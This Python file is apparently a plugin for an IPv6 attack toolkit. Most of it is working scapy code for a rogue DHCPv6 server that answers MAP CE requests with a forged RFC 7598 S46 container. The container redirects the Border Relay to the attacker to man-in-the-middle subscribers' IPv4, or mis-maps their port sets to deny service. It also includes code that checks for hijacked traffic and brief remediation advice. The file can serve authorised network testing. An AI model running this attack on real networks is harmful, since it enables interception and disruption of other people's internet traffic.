"""Rogue MAP-E/MAP-T provisioning via forged DHCPv6 S46 options (survey 6, RFC 7598).

Root cause: a MAP CE is configured entirely by DHCPv6. The Softwire46 options (RFC 7598)
carry the CE's whole mapping: OPTION_S46_CONT_MAPE/MAPT (the container) wraps one or more
OPTION_S46_RULE options (the Basic Mapping Rule - IPv6 prefix, IPv4 prefix, EA-bit length,
and an embedded OPTION_S46_PORTPARAMS giving the PSID offset/length) and an OPTION_S46_BR
(the Border Relay the CE tunnels to). None of it is authenticated (RFC 8415 Sec 22). A
rogue DHCPv6 server on the access segment that wins selection (Preference 255, RFC 8415
Sec 18.2.9) and returns a forged S46 container can:

  * **redirect the Border Relay** (forged OPTION_S46_BR) so every encapsulated IPv4 packet
    from the CE goes to the attacker - a MAP-E man-in-the-middle of the subscriber's IPv4;
  * **mis-map the CE** (forged rule prefixes / EA-length / PSID) so the CE derives the wrong
    MAP IPv6 address and the wrong restricted port set - it either collides with another
    subscriber's ports or falls outside any valid set, denying its IPv4 service.

Distinct from ``dhcpv6-rogue-server`` and ``dslite-aftr-name-spoof``: the lever here is the
RFC 7598 S46 container and the prize is the CE's entire MAP binding.

Reactive: sniff client->server DHCPv6; answer a Solicit with an Advertise and a
Request/Renew/Information-Request with a Reply, carrying the forged container.
"""
from __future__ import annotations

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6
from scapy.layers.l2 import Ether
from scapy.layers.dhcp6 import (
    DHCP6_Advertise,
    DHCP6_InfoRequest,
    DHCP6_Reply,
    DHCP6_Request,
    DHCP6_Solicit,
    DHCP6OptClientId,
    DHCP6OptIAAddress,
    DHCP6OptIA_NA,
    DHCP6OptPref,
    DHCP6OptServerId,
    DUID_LL,
)

try:
    from scapy.layers.dhcp6 import DHCP6_Renew
except Exception:  # pragma: no cover
    DHCP6_Renew = None

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption

ALL_DHCP = "ff02::1:2"
SERVER_PORT = 547
CLIENT_PORT = 546


class MAPES46Spoof(AttackPlugin):
    id = "mape-s46-spoof"
    name = "MAP-E/MAP-T rogue S46 provisioning (CE mis-map / BR hijack)"
    category = "mape"
    aliases = ("s46-spoof", "mape-provision-spoof", "map-option-spoof")
    description = (
        "Answer a MAP CE's DHCPv6 with a Preference-255 message carrying a forged RFC 7598 "
        "S46 container (rogue Border Relay + mapping rule/PSID) so the CE tunnels its IPv4 "
        "to the attacker or derives an unusable port set - MAP-E MITM or IPv4-service DoS."
    )
    survey_ref = "6"
    rfc_refs = ("RFC 7598", "RFC 7597 Sec 5", "RFC 8415 Sec 22", "RFC 8415 Sec 18.2.9",
                "RFC 7610", "RFC 9915")
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True
    efficacy = (
        "High where DHCPv6-Shield (RFC 7610) / SAVI are absent and the CE (re)provisions "
        "in the window; MAP-E/lw4o6 shows as proto-4 softwire to the rogue BR, MAP-T as "
        "translated IPv6 into the forged DMR."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("mode", "softwire type to forge", default="mape",
                         choices=["mape", "mapt", "lw4o6"]),
            PluginOption("br", "rogue Border Relay IPv6 address (MAP-E/lw4o6) / ignored for mapt",
                         default="2001:db8:ba5e::1"),
            PluginOption("ce-v4", "bound IPv4 address for mode=lw4o6 (OPTION_S46_V4V6BIND)",
                         default="198.51.100.5"),
            PluginOption("rule-ipv6", "forged Basic Mapping Rule IPv6 prefix",
                         default="2001:db8:ce00::"),
            PluginOption("rule-ipv6-len", "rule IPv6 prefix length", default=40, type=int),
            PluginOption("rule-ipv4", "forged rule IPv4 prefix", default="198.51.100.0"),
            PluginOption("rule-ipv4-len", "rule IPv4 prefix length", default=24, type=int),
            PluginOption("ea-len", "EA-bit length (RFC 7597; 0 collapses the CE's identity)",
                         default=16, type=int),
            PluginOption("psid", "forged PSID value", default=0, type=int),
            PluginOption("psid-len", "forged PSID length (sharing ratio = 2^len)",
                         default=8, type=int),
            PluginOption("psid-offset", "forged PSID offset (RFC 7597 'a')",
                         default=6, type=int),
            PluginOption("dmr", "MAP-T Default Mapping Rule prefix (mode=mapt)",
                         default="64:ff9b::"),
            PluginOption("dmr-len", "MAP-T DMR prefix length", default=96, type=int),
            PluginOption("preference", "DHCPv6 server preference (255 wins immediately)",
                         default=255, type=int),
            PluginOption("lease", "also hand out an IA_NA address (stateful CE)",
                         default=True, type=bool),
            PluginOption("offer", "IPv6 address to lease when stateful",
                         default="2001:db8:dead::ce"),
        ]

    # -------------------------------------------------- forged S46 container
    def _s46_option(self, ctx: AttackContext):
        portparams = wire.s46_portparams(
            psid=int(ctx.opt("psid", 0)),
            psid_len=int(ctx.opt("psid-len", 8)),
            offset=int(ctx.opt("psid-offset", 6)),
        )
        rule = wire.s46_rule(
            ipv4_prefix=ctx.opt("rule-ipv4", "198.51.100.0"),
            ipv4_prefix_len=int(ctx.opt("rule-ipv4-len", 24)),
            ipv6_prefix=ctx.opt("rule-ipv6", "2001:db8:ce00::"),
            ipv6_prefix_len=int(ctx.opt("rule-ipv6-len", 40)),
            ea_len=int(ctx.opt("ea-len", 16)),
            portparams=portparams,
        )
        mode = ctx.opt("mode", "mape")
        if mode == "mapt":
            dmr = wire.s46_dmr(ctx.opt("dmr", "64:ff9b::"), int(ctx.opt("dmr-len", 96)))
            return wire.s46_cont_mapt([rule], dmr)
        br = wire.s46_br(ctx.opt("br", "2001:db8:ba5e::1"))
        if mode == "lw4o6":
            bind = wire.s46_v4v6bind(
                ctx.opt("ce-v4", "198.51.100.5"),
                ctx.opt("rule-ipv6", "2001:db8:ce00::"),
                int(ctx.opt("rule-ipv6-len", 40)),
            )
            return wire.s46_cont_lw([br], [bind])
        return wire.s46_cont_mape([rule], [br])

    def sniff_filter(self, ctx: AttackContext) -> str:
        return f"udp and dst port {SERVER_PORT}"

    def _reply_for(self, ctx: AttackContext, trigger):
        is_solicit = trigger.haslayer(DHCP6_Solicit)
        is_inforeq = trigger.haslayer(DHCP6_InfoRequest)
        is_reqlike = trigger.haslayer(DHCP6_Request) or (
            DHCP6_Renew is not None and trigger.haslayer(DHCP6_Renew)
        )
        if not (is_solicit or is_inforeq or is_reqlike):
            return None

        msg = (trigger.getlayer(DHCP6_Solicit) or trigger.getlayer(DHCP6_Request)
               or trigger.getlayer(DHCP6_InfoRequest))
        if msg is None and DHCP6_Renew is not None:
            msg = trigger.getlayer(DHCP6_Renew)
        trid = getattr(msg, "trid", 0) if msg is not None else 0

        client_ip = trigger[IPv6].src if trigger.haslayer(IPv6) else "fe80::2"
        client_mac = trigger[Ether].src if trigger.haslayer(Ether) else "02:00:00:00:00:02"
        client_duid = (trigger[DHCP6OptClientId].duid
                       if trigger.haslayer(DHCP6OptClientId) else None)
        iaid = trigger[DHCP6OptIA_NA].iaid if trigger.haslayer(DHCP6OptIA_NA) else 0

        reply_cls = DHCP6_Advertise if is_solicit else DHCP6_Reply
        payload = reply_cls(trid=trid)
        payload /= DHCP6OptServerId(duid=DUID_LL(lladdr=ctx.src_mac))
        if client_duid is not None:
            payload /= DHCP6OptClientId(duid=client_duid)
        if bool(ctx.opt("lease", True)) and not is_inforeq:
            payload /= DHCP6OptIA_NA(
                iaid=iaid, T1=200, T2=300,
                ianaopts=[DHCP6OptIAAddress(addr=ctx.opt("offer", "2001:db8:dead::ce"),
                                            preflft=375, validlft=600)],
            )
        payload /= DHCP6OptPref(prefval=int(ctx.opt("preference", 255)))
        payload /= self._s46_option(ctx)

        eth = Ether(src=ctx.src_mac, dst=client_mac)
        return (eth / IPv6(src=ctx.src_ip, dst=client_ip)
                / UDP(sport=SERVER_PORT, dport=CLIENT_PORT) / payload)

    def respond(self, ctx: AttackContext, trigger) -> list:
        if trigger is None:
            return []
        reply = self._reply_for(ctx, trigger)
        return [reply] if reply is not None else []

    def synthetic_trigger(self, ctx: AttackContext):
        """A representative CE Solicit so a dry-run can preview the forged Advertise."""
        return (Ether(src="02:00:00:00:00:ce", dst=wire.ipv6_multicast_mac(ALL_DHCP))
                / IPv6(src="fe80::ce", dst=ALL_DHCP, hlim=1)
                / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
                / DHCP6_Solicit(trid=0xcecece)
                / DHCP6OptClientId(duid=DUID_LL(lladdr="02:00:00:00:00:ce"))
                / DHCP6OptIA_NA(iaid=0x0C0E0C0E))

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        mode = ctx.opt("mode", "mape")
        if mode == "mapt":
            return f"ip6 dst net {ctx.opt('dmr', '64:ff9b::')}/{int(ctx.opt('dmr-len', 96))}"
        return f"ip6 proto 4 and dst host {ctx.opt('br', '2001:db8:ba5e::1')}"

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        import ipaddress

        from scapy.layers.inet import IP
        from scapy.layers.inet6 import IPv6

        mode = ctx.opt("mode", "mape")
        if mode == "mapt":
            dmr = ctx.opt("dmr", "64:ff9b::")
            dmr_len = int(ctx.opt("dmr-len", 96))
            try:
                net = ipaddress.ip_network(f"{dmr}/{dmr_len}", strict=False)
            except Exception:
                net = None
            hits: list = []
            for pkt in observed:
                try:
                    if pkt.haslayer(IPv6) and not pkt.haslayer(IP):
                        dst = pkt[IPv6].dst
                        if net is None or ipaddress.ip_address(dst) in net:
                            hits.append((pkt[IPv6].src, dst))
                except Exception:
                    continue
            if not hits:
                return []
            ces = sorted({h[0] for h in hits})
            s = hits[0]
            return [{
                "type": "mape-ce-hijack",
                "title": "MAP-T CE routed translated IPv4 through the attacker's DMR",
                "severity": "high", "vantage": "observable",
                "rfc": "RFC 7599; RFC 7598",
                "detail": (
                    f"{len(ces)} CE(s) ({', '.join(ces)}) sent MAP-T-translated traffic into "
                    f"the forged DMR {dmr}/{dmr_len}, so their IPv4 service transits the "
                    "attacker's translator."
                ),
                "evidence": f"{len(hits)} packet(s); e.g. {s[0]} -> {s[1]}",
                "remediation": self.remediation(),
            }]
        br = ctx.opt("br", "2001:db8:ba5e::1")
        hits = []
        for pkt in observed:
            try:
                if pkt.haslayer(IPv6) and pkt.haslayer(IP):
                    outer = pkt[IPv6]
                    inner = pkt[IP]
                    hits.append((outer.src, outer.dst, inner.src, inner.dst))
            except Exception:
                continue
        if not hits:
            return []
        ces = sorted({h[0] for h in hits})
        s = hits[0]
        return [{
            "type": "mape-ce-hijack",
            "title": "MAP CE re-homed its MAP-E/lw4o6 softwire to the attacker's BR",
            "severity": "high", "vantage": "observable",
            "rfc": "RFC 7598; RFC 7597 Sec 5",
            "detail": (
                f"{len(ces)} CE(s) ({', '.join(ces)}) built their IPv4-in-IPv6 softwire to "
                f"the attacker's forged Border Relay {br}, so their IPv4 service is "
                "man-in-the-middled at the attacker."
            ),
            "evidence": (
                f"{len(hits)} encapsulated IPv4 packet(s); e.g. outer {s[0]} -> {s[1]} "
                f"carrying inner {s[2]} -> {s[3]}"
            ),
            "remediation": self.remediation(),
        }]

    def remediation(self) -> str:
        return (
            "Deploy DHCPv6-Shield (RFC 7610 / BCP 199) and SAVI-DHCP (RFC 7513) on the "
            "access network so only the trusted provisioning server's DHCPv6 reaches CEs. "
            "Where feasible, derive/verify MAP parameters over an authenticated channel and "
            "reject S46 containers whose BR is not within the provider's expected prefix."
        )
